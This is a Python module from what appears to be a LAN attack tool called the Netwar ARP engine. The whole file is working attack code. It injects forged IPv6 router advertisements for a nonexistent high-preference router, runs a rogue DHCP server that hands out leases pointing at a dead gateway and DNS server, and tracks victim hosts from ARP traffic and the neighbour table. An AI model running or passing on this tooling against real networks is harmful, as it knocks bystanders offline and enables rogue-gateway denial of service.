#!/usr/bin/env python3
"""Link operations for the Netwar ARP engine.

Everything here is deliberately independent of arp.py's policy decisions:

  * raw sockets are always bound to one interface with SO_BINDTODEVICE, so a
    multi-homed host (Wi-Fi plus a phone tether) can never leak a frame onto
    the control link;
  * the IPv6 router advertisement advertises a router and prefix that do not
    exist, with a short lifetime and high preference, so hosts install a dead
    default route instead of merely dropping the working one;
  * the secondary DHCP responder answers DISCOVER/REQUEST with a lease that
    points at a dead gateway and DNS server;
  * HostTable keeps the target list alive from ARP chatter and the kernel
    neighbour table after the one start-up sweep.

No module-level privilege is needed to import this file or to build frames.
"""

import ipaddress
import os
import random
import re
import socket
import struct
import subprocess
import threading
import time

ETH_P_ARP = 0x0806
ETH_P_IP = 0x0800
ETH_P_IPV6 = 0x86DD
IPPROTO_UDP = 17
IPPROTO_ICMPV6 = 58
BCAST_MAC = "ff:ff:ff:ff:ff:ff"
ZERO_MAC = "00:00:00:00:00:00"
ALL_NODES_MAC = "33:33:00:00:00:01"

RA_INTERVAL_S = 10.0
RA_LIFETIME_S = 30
RA_PREFIX = "fd00:dead:beef::"
RA_ROUTER = "fd00:dead:beef::1"

DHCP_DEAD_GATEWAY = "192.0.2.1"
DHCP_DEAD_DNS = "203.0.113.53"
DHCP_POOL = "192.0.2.0/24"
DHCP_MAX_PACKETS = 800
DHCP_MAX_PPS = 30
DHCP_LEASE_S = 60


def log(msg):
    print("[linkops] %s" % msg, flush=True)


def valid_mac(mac):
    return bool(re.match(r"^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$", str(mac)))


def mac_bytes(mac):
    return bytes(int(p, 16) for p in mac.split(":"))


def bytes_to_mac(b):
    return ":".join("%02x" % x for x in b)


def csum16(data):
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def open_raw(iface, eth_type):
    """A raw socket pinned to `iface`; SO_BINDTODEVICE is the only guarantee."""
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                         socket.htons(eth_type))
    if hasattr(socket, "SO_BINDTODEVICE"):
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE,
                        iface.encode() + b"\x00")
    sock.bind((iface, 0))
    return sock


def iface_ipv4_plen(iface):
    """(address, prefix length) of `iface`, or (None, None)."""
    try:
        out = subprocess.run(["ip", "-4", "-o", "addr", "show", "dev", iface],
                             capture_output=True, text=True, timeout=4).stdout
    except Exception:
        return None, None
    m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/(\d+)", out)
    if not m:
        return None, None
    return m.group(1), int(m.group(2))


def iface_mac(iface):
    try:
        with open("/sys/class/net/%s/address" % iface) as fh:
            mac = fh.read().strip().lower()
    except Exception:
        return None
    return mac if valid_mac(mac) else None


def iface_channel(iface):
    """Current channel of `iface`, or None when `iw` cannot tell us."""
    try:
        out = subprocess.run(["iw", "dev", iface, "info"],
                             capture_output=True, text=True, timeout=4).stdout
    except Exception:
        return None
    m = re.search(r"channel (\d+)", out)
    return int(m.group(1)) if m else None


def link_local(mac):
    b = mac_bytes(mac)
    eui = bytes([b[0] ^ 0x02, b[1], b[2], 0xFF, 0xFE, b[3], b[4], b[5]])
    return "fe80::" + ":".join("%x" % ((eui[i] << 8) | eui[i + 1])
                               for i in (0, 2, 4, 6))


# ---------------------------------------------------------------------------
# IPv6 router advertisement: a dead default route, not just a dropped one
# ---------------------------------------------------------------------------

def _icmpv6_ra(src6, router6, prefix6, lifetime, withdraw, pref=0xC0):
    """Router advertisement body with SLLA + PIO options.

    `pref` is the RFC 4191 default-router-preference field (0xC0 = high).
    Withdraw uses lifetime 0 and a zero prefix lifetime, which removes the
    dead default instead of replacing it with another one.
    """
    flags = (pref & 0xC0) >> 6 << 3
    body = struct.pack("!BBHBBHII", 134, 0, 0, 255,
                       flags, lifetime & 0xFFFF, 0, 0)
    # SLLA
    body += bytes([1, 1]) + mac_bytes(prefix6["mac"])
    valid = 0 if withdraw else max(0, lifetime * 2)
    preferred = 0 if withdraw else max(0, lifetime)
    pio_flags = 0 if withdraw else 0xC0          # on-link + autonomous
    body += (bytes([3, 4, prefix6["plen"]]) + bytes([pio_flags]) +
             struct.pack("!III", valid, preferred, 0) +
             ipaddress.IPv6Address(prefix6["prefix"]).packed)
    src = ipaddress.IPv6Address(src6).packed
    dst = ipaddress.IPv6Address("ff02::1").packed
    pseudo = src + dst + struct.pack("!I", len(body)) + b"\x00\x00\x00" + \
        bytes([IPPROTO_ICMPV6])
    ck = csum16(pseudo + body)
    return body[:2] + struct.pack("!H", ck) + body[4:]


def ra_frame(my_mac, prefix=RA_PREFIX, plen=64, router=RA_ROUTER,
             lifetime=RA_LIFETIME_S, withdraw=False, pref=0xC0,
             dst_mac=None):
    if withdraw:
        lifetime = 0          # withdrawals must never advertise a live router
    src6 = link_local(my_mac)
    body = _icmpv6_ra(src6, router, {"prefix": prefix, "plen": plen,
                                     "mac": my_mac},
                      lifetime, withdraw, pref)
    ip6 = (struct.pack("!I", 0x60000000) + struct.pack("!H", len(body)) +
           bytes([IPPROTO_ICMPV6, 255]) +
           ipaddress.IPv6Address(src6).packed +
           ipaddress.IPv6Address("ff02::1").packed)
    eth = (mac_bytes(dst_mac or ALL_NODES_MAC) + mac_bytes(my_mac) +
           struct.pack("!H", ETH_P_IPV6))
    return eth + ip6 + body


def ra_frames(my_mac, macs, prefix=RA_PREFIX, plen=64, router=RA_ROUTER,
              lifetime=RA_LIFETIME_S, withdraw=False, pref=0xC0):
    """One RA to all-nodes and one unicast RA per host MAC."""
    out = []
    for mac in list(macs or ()):
        out.append(ra_frame(my_mac, prefix, plen, router, lifetime,
                            withdraw, pref))
        out.append(ra_frame(my_mac, prefix, plen, router, lifetime,
                            withdraw, pref, dst_mac=mac))
    return out or [ra_frame(my_mac, prefix, plen, router, lifetime,
                            withdraw, pref)]


class RAInjector(threading.Thread):
    """Advertise a dead router for as long as the cut runs."""

    def __init__(self, iface, my_mac, macs=None, interval=RA_INTERVAL_S,
                 lifetime=RA_LIFETIME_S, prefix=RA_PREFIX, plen=64,
                 router=RA_ROUTER):
        threading.Thread.__init__(self, daemon=True)
        self.iface = iface
        self.my_mac = my_mac
        self.macs = macs
        self.lifetime = lifetime
        self.prefix = prefix
        self.plen = plen
        self.router = router
        self.interval = interval
        self.stop_evt = threading.Event()
        self.frame = ra_frame(my_mac, prefix, plen, router, lifetime)
        self.withdraw_frame = ra_frame(my_mac, prefix, plen, router, 0,
                                       withdraw=True)
        self.sock = None
        self.sent = 0
        try:
            self.sock = open_raw(iface, ETH_P_IPV6)
        except OSError as e:
            log("RA injection disabled (%s)" % e)

    def targets(self):
        macs = self.macs
        if callable(macs):
            macs = macs()
        return list(macs or ())

    def run(self):
        if not self.sock:
            return
        while not self.stop_evt.is_set():
            for frame in ra_frames(self.my_mac, self.targets(),
                                   self.prefix, self.plen, self.router,
                                   self.lifetime):
                try:
                    self.sock.send(frame)
                    self.sent += 1
                except OSError:
                    pass
            self.stop_evt.wait(self.interval)

    def withdraw(self):
        if not self.sock:
            return
        frames = ra_frames(self.my_mac, self.targets(), self.prefix,
                           self.plen, self.router, 0, withdraw=True)
        for _ in range(2):
            for frame in frames:
                try:
                    self.sock.send(frame)
                except OSError:
                    pass
            time.sleep(0.1)

    def stop(self):
        self.stop_evt.set()
        try:
            if self.sock:
                self.sock.close()
        except OSError:
            pass


def ra_withdrawn(capture_frames):
    """True when a captured RA series ends with a lifetime-0 advertisement."""
    last = None
    for frame in capture_frames:
        if len(frame) >= 14 + 40 and struct.unpack("!H", frame[12:14])[0] == \
                ETH_P_IPV6 and frame[54] == 134:
            last = frame
    if last is None:
        return False
    # eth(14) + IPv6(40) + type/code/checksum(4) + hop limit(1) + flags(1)
    return struct.unpack("!H", last[60:62])[0] == 0


# ---------------------------------------------------------------------------
# DHCP: a second responder handing out a lease that cannot work
# ---------------------------------------------------------------------------

def _ip4(raw):
    return socket.inet_aton(raw)


def dhcp_packet(msg_type, xid, chaddr, yiaddr, server_ip, gateway_ip,
                dns_ip, lease=DHCP_LEASE_S, subnet_mask="255.255.255.0",
                randomize_chaddr=True):
    """A broadcast DHCP OFFER (2) or ACK (5)."""
    if randomize_chaddr:
        # The responder deliberately does not echo the client's hardware
        # address: the lease is a decoy, not an address anyone should use.
        chaddr = "02:%02x:%02x:%02x:%02x:%02x" % tuple(
            random.randrange(256) for _ in range(5))
    bootp = struct.pack("!BBBBIHH", 2, 1, 6, 0, xid, 0, 0x8000)
    bootp += _ip4("0.0.0.0") + _ip4(yiaddr) + _ip4(server_ip) + _ip4("0.0.0.0")
    bootp += mac_bytes(chaddr) + b"\x00" * 10
    bootp += b"\x00" * 64 + b"\x00" * 128
    bootp += struct.pack("!I", 0x63825363)
    opts = bytes([53, 1, msg_type,
                  54, 4]) + _ip4(server_ip)
    opts += bytes([51, 4]) + struct.pack("!I", lease)
    opts += bytes([1, 4]) + _ip4(subnet_mask)
    opts += bytes([3, 4]) + _ip4(gateway_ip)
    opts += bytes([6, 4]) + _ip4(dns_ip)
    opts += bytes([255])
    payload = bootp + opts
    if len(payload) < 300:
        payload += b"\x00" * (300 - len(payload))
    udp = struct.pack("!HHHH", 67, 68, 8 + len(payload), 0) + payload
    total = 20 + len(udp)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total,
                     random.randrange(1, 65535), 0, 64, IPPROTO_UDP, 0,
                     _ip4(server_ip), _ip4("255.255.255.255"))
    ip = ip[:10] + struct.pack("!H", csum16(ip)) + ip[12:]
    eth = (mac_bytes(BCAST_MAC) + mac_bytes(server_ip and
                                           "02:00:00:00:00:01") +
           struct.pack("!H", ETH_P_IP))
    # The Ethernet source is the sender's real MAC; the caller rewrites it.
    return eth + ip + udp


def parse_dhcp(data):
    """(msg_type, xid, chaddr) from a captured DHCP client packet, or None."""
    if len(data) < 14 + 20 + 8 + 240:
        return None
    if struct.unpack("!H", data[12:14])[0] != ETH_P_IP:
        return None
    ihl = (data[14] & 0x0F) * 4
    if data[14 + 9] != IPPROTO_UDP:
        return None
    udp_off = 14 + ihl
    if struct.unpack("!H", data[udp_off + 2:udp_off + 4])[0] != 67:
        return None
    dhcp = data[udp_off + 8:]
    if len(dhcp) < 240 or struct.unpack("!I", dhcp[236:240])[0] != 0x63825363:
        return None
    if dhcp[0] != 1:                       # BOOTREQUEST only
        return None
    xid = struct.unpack("!I", dhcp[4:8])[0]
    chaddr = bytes_to_mac(dhcp[28:34])
    off, msg_type = 240, None
    while off < len(dhcp):
        code = dhcp[off]
        if code == 255:
            break
        if code == 0:
            off += 1
            continue
        if off + 1 >= len(dhcp):
            break
        length = dhcp[off + 1]
        value = dhcp[off + 2:off + 2 + length]
        if code == 53 and value:
            msg_type = value[0]
        off += 2 + length
    if msg_type is None:
        return None
    return msg_type, xid, chaddr


class DHCPResponder(threading.Thread):
    """Answer DISCOVER/REQUEST with a dead-gateway lease, rate limited."""

    def __init__(self, iface, my_mac, server_ip="192.0.2.254",
                 gateway_ip=DHCP_DEAD_GATEWAY, dns_ip=DHCP_DEAD_DNS,
                 max_packets=DHCP_MAX_PACKETS, max_pps=DHCP_MAX_PPS):
        threading.Thread.__init__(self, daemon=True)
        self.iface = iface
        self.my_mac = my_mac
        self.server_ip = server_ip
        self.gateway_ip = gateway_ip
        self.dns_ip = dns_ip
        self.max_packets = max_packets
        self.max_pps = max_pps
        self.stop_evt = threading.Event()
        self.sent = 0
        self.offered = {}
        self.sock = None
        self.pool = list(ipaddress.ip_network(DHCP_POOL).hosts())[1:200]
        try:
            self.sock = open_raw(iface, ETH_P_IP)
            self.sock.settimeout(0.3)
        except OSError as e:
            log("DHCP responder disabled (%s)" % e)

    def _build(self, msg_type, xid):
        yi = self.offered.get(xid) or str(
            random.choice(self.pool) if self.pool else "192.0.2.100")
        frame = dhcp_packet(msg_type, xid, ZERO_MAC, yi, self.server_ip,
                            self.gateway_ip, self.dns_ip)
        return frame[:6] + mac_bytes(self.my_mac) + frame[12:]

    def handle(self, data):
        parsed = parse_dhcp(data)
        if not parsed:
            return False
        msg_type, xid, _chaddr = parsed
        if msg_type == 1 and xid not in self.offered:
            self.offered[xid] = str(random.choice(self.pool))
            self._send(self._build(2, xid))
            return True
        if msg_type == 3 and xid in self.offered:
            self._send(self._build(5, xid))
            return True
        return False

    def _send(self, frame):
        if self.sent >= self.max_packets:
            return
        try:
            self.sock.send(frame)
            self.sent += 1
        except OSError:
            pass

    def run(self):
        if not self.sock:
            return
        pace = 1.0 / float(self.max_pps)
        while not self.stop_evt.is_set() and self.sent < self.max_packets:
            try:
                data = self.sock.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                return
            started = time.monotonic()
            self.handle(data)
            left = pace - (time.monotonic() - started)
            if left > 0:
                self.stop_evt.wait(left)
            if len(self.offered) > 512:
                self.offered.clear()

    def stop(self):
        self.stop_evt.set()
        try:
            if self.sock:
                self.sock.close()
        except OSError:
            pass


# ---------------------------------------------------------------------------
# host table: one sweep, then chatter + neighbour table
# ---------------------------------------------------------------------------

class HostTable(object):
    """Target set that survives on ARP chatter after the start-up sweep."""

    def __init__(self, subnet, protected):
        self.subnet = subnet
        self.protected = set(protected or ())
        self.lock = threading.Lock()
        self.hosts = {}
        self.resweep = threading.Event()
        self.channel = None
        self.sweeps = 0

    def update(self, ip, mac):
        if not mac or mac == ZERO_MAC or ip in self.protected:
            return False
        try:
            if ipaddress.ip_address(ip) not in self.subnet:
                return False
        except ValueError:
            return False
        with self.lock:
            if self.hosts.get(ip) == mac:
                return False
            self.hosts[ip] = mac
        return True

    def merge(self, rows):
        added = 0
        for ip, mac in rows:
            if self.update(ip, mac):
                added += 1
        return added

    def snapshot(self):
        with self.lock:
            return dict(self.hosts)

    def __len__(self):
        with self.lock:
            return len(self.hosts)


class HostMonitor(threading.Thread):
    """Feed HostTable from the wire and from `ip neigh`; flag slow re-sweeps."""

    def __init__(self, iface, table, min_hosts=20, neigh_every=5.0,
                 channel_every=5.0):
        threading.Thread.__init__(self, daemon=True)
        self.iface = iface
        self.table = table
        self.min_hosts = min_hosts
        self.neigh_every = neigh_every
        self.channel_every = channel_every
        self.stop_evt = threading.Event()
        self.sock = None
        try:
            self.sock = open_raw(iface, ETH_P_ARP)
            self.sock.settimeout(0.3)
        except OSError as e:
            log("host monitor disabled (%s)" % e)

    def _neigh(self):
        try:
            out = subprocess.run(["ip", "neigh", "show", "dev", self.iface],
                                 capture_output=True, text=True,
                                 timeout=4).stdout
        except Exception:
            return []
        rows = []
        for line in out.splitlines():
            f = line.split()
            if len(f) >= 5 and f[3] == "lladdr":
                rows.append((f[0], f[4].lower()))
        return rows

    def run(self):
        if not self.sock:
            return
        last_neigh = 0.0
        last_channel = 0.0
        while not self.stop_evt.is_set():
            now = time.monotonic()
            if now - last_neigh >= self.neigh_every:
                last_neigh = now
                self.table.merge(self._neigh())
            if now - last_channel >= self.channel_every:
                last_channel = now
                channel = iface_channel(self.iface)
                if channel is not None:
                    if self.table.channel is None:
                        self.table.channel = channel
                    elif channel != self.table.channel:
                        self.table.channel = channel
                        self.table.resweep.set()
            if len(self.table) < self.min_hosts:
                self.table.resweep.set()
            try:
                data = self.sock.recv(2048)
            except socket.timeout:
                continue
            except OSError:
                return
            if len(data) < 42:
                continue
            if struct.unpack("!H", data[12:14])[0] != ETH_P_ARP:
                continue
            op = struct.unpack("!H", data[20:22])[0]
            if op not in (1, 2):
                continue
            spa = socket.inet_ntoa(data[28:32])
            sha = bytes_to_mac(data[22:28])
            if spa == "0.0.0.0":
                continue
            self.table.update(spa, sha)

    def stop(self):
        self.stop_evt.set()
        try:
            if self.sock:
                self.sock.close()
        except OSError:
            pass
